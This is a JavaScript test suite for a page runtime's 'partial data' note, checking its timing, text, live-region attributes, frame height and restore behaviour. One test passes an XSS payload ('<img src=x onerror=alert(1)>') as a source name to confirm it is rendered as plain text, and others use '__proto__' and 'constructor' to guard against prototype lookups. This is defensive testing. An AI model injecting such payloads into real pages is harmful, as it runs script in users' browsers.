const rowsOf = (n) => Array.from({ length: n }, (_, i) => ({ i }));

test("partial note: shown when a cut source's complete flag is never read", async () => {
	const rt = bootRuntime(["orders"]);
	await rt.load("orders", rowsOf(3), false);
	rt.advance(IDLE - 1);
	assert.equal(rt.children.length, 0, "not before the idle window ends");
	rt.advance(1);
	assert.equal(rt.children.length, 1);
	const note = rt.note();
	assert.equal(
		note.textContent,
		"Partial data: orders returned only the first 3 rows; more exist, so the figures may be incomplete."
	);
	assert.equal(note.attrs.role, "status");
	assert.equal(note.attrs["aria-live"], "polite");
	assert.match(note.style.cssText, /var\(--jd-muted/);
	assert.doesNotMatch(note.style.cssText, /#[0-9a-f]{3,6}|rgb|hsl/i);
});

test("partial note: a page that reads .complete gets no note", async () => {
	const rt = bootRuntime(["orders"]);
	const rows = await rt.load("orders", rowsOf(2), false);
	assert.equal(rows.complete, false);
	rt.advance(IDLE * 3);
	assert.equal(rt.children.length, 0);
});

test("partial note: reading the flag after the note shows removes it", async () => {
	const rt = bootRuntime(["orders"]);
	const rows = await rt.load("orders", rowsOf(2), false);
	rt.body.baseHeight = 190;
	rt.advance(IDLE);
	assert.equal(rt.children.length, 1);
	const heightsBefore = rt.posted.filter((m) => m.type === "height").length;
	assert.equal(rows.complete, false);
	assert.equal(rt.children.length, 0);
	const heightsAfter = rt.posted.filter((m) => m.type === "height").length;
	assert.ok(
		heightsAfter > heightsBefore,
		"a height message follows the removal, so the frame shrinks"
	);
	assert.equal(
		rt.posted.filter((m) => m.type === "height").pop().height,
		190,
		"the frame shrinks to the base height"
	);
});

test("partial note: a note that comes back after removal writes its text after it is attached", async () => {
	const rt = bootRuntime(["orders"]);
	const rows = await rt.load("orders", rowsOf(2), false);
	rt.advance(IDLE);
	const el = rt.note();
	assert.equal(rows.complete, false);
	assert.equal(rt.children.length, 0);
	const writesBefore = el.detachedWrites;
	await rt.load("orders", rowsOf(3), false);
	rt.advance(IDLE);
	assert.equal(rt.children.length, 1);
	assert.equal(rt.note(), el, "the same element is re-attached");
	assert.equal(
		el.detachedWrites,
		writesBefore,
		"no text was written while the element was detached"
	);
});

test("partial note: a fault while drawing the note is not reported as a page error", async () => {
	const rt = bootRuntime(["orders"]);
	const rows = await rt.load("orders", rowsOf(2), false);
	rt.body.appendChild = () => {
		throw new Error("append refused");
	};
	rt.advance(IDLE);
	assert.equal(rt.posted.filter((m) => m.type === "page-error").length, 0);
	assert.equal(rows.complete, false);
});

test("partial note: the posted height is the body height at the time of the note", async () => {
	const rt = bootRuntime(["orders"]);
	await rt.load("orders", rowsOf(2), false);
	rt.body.baseHeight = 190;
	rt.advance(IDLE);
	const last = rt.posted.filter((m) => m.type === "height").pop();
	assert.equal(
		last.height,
		240,
		"190 base plus one 50 px note, measured after the note is added"
	);
});

test("partial note: the text is written only after the note is in the document (live region)", async () => {
	const rt = bootRuntime(["orders"]);
	await rt.load("orders", rowsOf(2), false);
	rt.advance(IDLE);
	assert.equal(rt.children.length, 1);
	assert.equal(rt.note().detachedWrites, 0, "the element was attached before its text was set");
});

test("partial note: reading the flag again after it was read posts no further height", async () => {
	const rt = bootRuntime(["orders"]);
	const rows = await rt.load("orders", rowsOf(2), false);
	rt.advance(IDLE);
	assert.equal(rows.complete, false);
	const heightsAfterFirstRead = rt.posted.filter((m) => m.type === "height").length;
	assert.equal(rows.complete, false);
	assert.equal(rt.posted.filter((m) => m.type === "height").length, heightsAfterFirstRead);
});

test("partial note: the note's css sets overflow-wrap so a long source name cannot widen the frame", async () => {
	const rt = bootRuntime(["orders"]);
	await rt.load("orders", rowsOf(2), false);
	rt.advance(IDLE);
	assert.match(rt.note().style.cssText, /overflow-wrap:anywhere/);
});

test("partial note: a source named __proto__ is listed by name, not confused with the record map", async () => {
	const rt = bootRuntime(["__proto__"]);
	await rt.load("__proto__", rowsOf(3), false);
	rt.advance(IDLE);
	assert.equal(rt.children.length, 1);
	assert.equal(
		rt.note().textContent,
		"Partial data: __proto__ returned only the first 3 rows; more exist, so the figures may be incomplete."
	);
});

test("partial note: none for complete true or an absent flag", async () => {
	const rt = bootRuntime(["a", "b"]);
	await rt.load("a", rowsOf(2), true);
	await rt.load("b", rowsOf(2));
	rt.advance(IDLE * 3);
	assert.equal(rt.children.length, 0);
});

test("partial note: two cut sources share one element naming both", async () => {
	const rt = bootRuntime(["a", "b"]);
	await rt.load("a", rowsOf(1), false);
	await rt.load("b", rowsOf(5), false);
	rt.advance(IDLE);
	assert.equal(rt.children.length, 1);
	assert.equal(
		rt.note().textContent,
		"Partial data: a returned only the first 1 row; b returned only the first 5 rows; more exist, so the figures may be incomplete."
	);
});

test("partial note: a height message follows the note, so the parent frame grows to show it", async () => {
	const rt = bootRuntime(["a"]);
	await rt.load("a", rowsOf(2), false);
	const heightsBefore = rt.posted.filter((m) => m.type === "height").length;
	rt.advance(IDLE);
	assert.equal(rt.children.length, 1);
	const heightsAfter = rt.posted.filter((m) => m.type === "height").length;
	assert.ok(heightsAfter > heightsBefore, "a height message is posted when the note is drawn");
});

test("partial note: waits while another request is in flight", async () => {
	const rt = bootRuntime(["a", "b"]);
	const slow = rt.ask("b");
	await rt.load("a", rowsOf(2), false);
	rt.advance(IDLE * 3);
	assert.equal(rt.children.length, 0, "b is still pending, so the check keeps waiting");
	await slow.answer(rowsOf(1), true);
	rt.advance(IDLE);
	assert.equal(rt.children.length, 1);
});

test("partial note: a later complete run of the same source clears it; a re-run updates it", async () => {
	const rt = bootRuntime(["orders"]);
	await rt.load("orders", rowsOf(2), false);
	rt.advance(IDLE);
	const note = rt.note();
	await rt.load("orders", rowsOf(4), false);
	rt.advance(IDLE);
	assert.equal(rt.children.length, 1, "no duplicate");
	assert.equal(rt.note(), note);
	assert.match(note.textContent, /first 4 rows/);
	await rt.load("orders", rowsOf(9), true);
	rt.advance(IDLE);
	assert.equal(rt.children.length, 0);
	await rt.load("orders", rowsOf(2), false);
	rt.advance(IDLE);
	assert.equal(rt.note(), note, "the same element is reused");
});

test("partial note: the data the page gets is unchanged", async () => {
	const rt = bootRuntime(["orders"]);
	const rows = await rt.load("orders", rowsOf(2), false);
	assert.equal(JSON.stringify(rows), '[{"i":0},{"i":1}]');
	assert.deepEqual(Object.keys(rows), ["0", "1"]);
	const d = Object.getOwnPropertyDescriptor(rows, "complete");
	assert.equal(d.enumerable, false);
	assert.equal(typeof d.get, "function");
	rt.advance(IDLE);
	assert.equal(rt.children.length, 1, "serializing and key listing did not count as a read");
});

test("partial note: source names are set as text, never parsed as markup", async () => {
	const evil = "<img src=x onerror=alert(1)>";
	const rt = bootRuntime([evil]);
	await rt.load(evil, rowsOf(2), false);
	rt.advance(IDLE);
	assert.equal(
		rt.note().textContent,
		`Partial data: ${evil} returned only the first 2 rows; more exist, so the figures may be incomplete.`
	);
	assert.ok(!("innerHTML" in rt.note()));
	assert.ok(
		!/innerHTML/.test(
			RUNTIME_JS.slice(
				RUNTIME_JS.indexOf("var partialNote"),
				RUNTIME_JS.indexOf("function boot")
			)
		)
	);
});

test("partial note: a cut with no rows gets no note", async () => {
	const rt = bootRuntime(["orders"]);
	await rt.load("orders", [], false);
	rt.advance(IDLE * 2);
	assert.equal(rt.children.length, 0);
});

test("partial note: a note the page empties out of its body is put back", async () => {
	const rt = bootRuntime(["orders"]);
	await rt.load("orders", rowsOf(3), false);
	rt.advance(IDLE);
	const first = rt.note();
	rt.replaceBody();
	assert.equal(rt.children.length, 1);
	assert.equal(rt.note(), first);
	assert.equal(
		first.textContent,
		"Partial data: orders returned only the first 3 rows; more exist, so the figures may be incomplete."
	);
});

test("partial note: after the page reads the flag, a body change does not bring it back", async () => {
	const rt = bootRuntime(["orders"]);
	const rows = await rt.load("orders", rowsOf(3), false);
	rt.advance(IDLE);
	assert.equal(rt.children.length, 1);
	assert.equal(rows.complete, false);
	assert.equal(rt.children.length, 0, "reading the flag removes the note");
	rt.replaceBody();
	assert.equal(rt.children.length, 0);
});

test("partial note: one observer, on the root and the body, however often the note is drawn", async () => {
	const rt = bootRuntime(["orders"]);
	await rt.load("orders", rowsOf(3), false);
	rt.advance(IDLE);
	rt.replaceBody();
	rt.replaceBody();
	assert.equal(rt.observers.length, 1);
	assert.equal(rt.observed.length, 2, "the root, then the body, each observed once");
	assert.ok(rt.observed.every((o) => o.options.childList === true));
	assert.ok(rt.observed.some((o) => o.target === rt.body));
});

test("partial note: a page that swaps its body element gets the note back", async () => {
	const rt = bootRuntime(["orders"]);
	await rt.load("orders", rowsOf(3), false);
	rt.advance(IDLE);
	rt.swapBody();
	assert.equal(rt.children.length, 1);
	assert.equal(
		rt.note().textContent,
		"Partial data: orders returned only the first 3 rows; more exist, so the figures may be incomplete."
	);
	assert.equal(rt.observers.length, 1);
	assert.ok(
		rt.observed.some((o) => o.target === rt.body),
		"the new body is watched"
	);
});

test("partial note: a body missing when the idle window ends gets the note when it returns", async () => {
	const rt = bootRuntime(["orders"]);
	await rt.load("orders", rowsOf(3), false);
	rt.setBody(null);
	rt.advance(IDLE);
	assert.equal(rt.children.length, 0);
	rt.swapBody();
	assert.equal(rt.children.length, 1);
	assert.equal(
		rt.note().textContent,
		"Partial data: orders returned only the first 3 rows; more exist, so the figures may be incomplete."
	);
});

test("partial note: a fresh cut after the cap gets a fresh restore budget", async () => {
	const rt = bootRuntime(["orders"]);
	await rt.load("orders", rowsOf(3), false);
	rt.advance(IDLE);
	for (let i = 0; i < 20; i++) rt.replaceBody();
	rt.replaceBody();
	assert.equal(rt.children.length, 0, "the cap is reached");
	await rt.load("orders", rowsOf(4), false);
	rt.advance(IDLE);
	assert.equal(rt.children.length, 1, "the new cut draws the note");
	rt.replaceBody();
	assert.equal(rt.children.length, 1, "and the budget is fresh");
});

test("partial note: unrelated body changes do not use up the restores", async () => {
	const rt = bootRuntime(["orders"]);
	await rt.load("orders", rowsOf(3), false);
	rt.advance(IDLE);
	const note = rt.note();
	for (let i = 0; i < 25; i++) {
		rt.body.appendChild({});
		rt.fire();
	}
	rt.replaceBody();
	assert.equal(rt.children.length, 1, "still restored after 25 unrelated changes");
	assert.equal(rt.note(), note);
});

test("partial note: after the page reads the flag, a new cut waits for the idle window", async () => {
	const rt = bootRuntime(["orders"]);
	const first = await rt.load("orders", rowsOf(3), false);
	rt.advance(IDLE);
	assert.equal(rt.children.length, 1);
	assert.equal(first.complete, false);
	assert.equal(rt.children.length, 0, "reading the flag removes the note");
	await rt.load("orders", rowsOf(4), false);
	rt.replaceBody();
	assert.equal(rt.children.length, 0, "no note before the new idle window ends");
});

test("partial note: a body change before the idle window draws nothing", async () => {
	const rt = bootRuntime(["orders"]);
	await rt.load("orders", rowsOf(3), false);
	rt.replaceBody();
	assert.equal(rt.children.length, 0);
});

test("partial note: the page can strip the note 20 times, then the restore stops", async () => {
	const rt = bootRuntime(["orders"]);
	await rt.load("orders", rowsOf(3), false);
	rt.advance(IDLE);
	for (let i = 0; i < 20; i++) {
		rt.replaceBody();
		assert.equal(rt.children.length, 1, `restore ${i + 1}`);
	}
	rt.replaceBody();
	assert.equal(rt.children.length, 0);
});

test("partial note: without a MutationObserver the note still shows", async () => {
	const rt = bootRuntime(["orders"], { noObserver: true });
	await rt.load("orders", rowsOf(3), false);
	rt.advance(IDLE);
	assert.equal(rt.children.length, 1);
	assert.equal(rt.observers.length, 0);
});

test(
	"sources: an undeclared name such as constructor is refused, not read from the prototype",
	{ timeout: 2000 },
	async () => {
		const rt = bootRuntime(["orders"]);
		for (const name of ["constructor", "toString"]) {
			const err = await rt
				.api()
				.data(name)
				.then(
					() => null,
					(e) => e
				);
			assert.equal(err && err.code, "NotFound", name);
		}
		assert.equal(rt.posted.filter((m) => m.type === "data").length, 0);
	}
);

test("RUNTIME_JS: data:result resolves through asRows", () => {
	assert.ok(RUNTIME_JS.includes("asRows(d.rows, d.complete, rec && rec.onRead)"));
});

test("an uncaught page error is posted to the parent once, capped", () => {
	const rt = bootRuntime([]);
	rt.handlers.error({ message: "x".repeat(500) });
	rt.handlers.unhandledrejection({ reason: new Error("second") });
	const errs = rt.posted.filter((m) => m.type === "page-error");
	assert.equal(errs.length, 1);
	assert.equal(errs[0].jarvis, 1);
	assert.equal(errs[0].message.length, 300);
});

test("partial note: after a render fault the observer is armed, so the note is drawn once the fault clears", async () => {
	const rt = bootRuntime(["orders"]);
	await rt.load("orders", rowsOf(2), false);
	const realAppend = rt.body.appendChild;
	rt.body.appendChild = () => {
		throw new Error("append refused");
	};
	rt.advance(IDLE);
	rt.body.appendChild = realAppend;
	rt.fire();
	assert.equal(rt.children.length, 1, "the note is drawn once the fault clears");
});
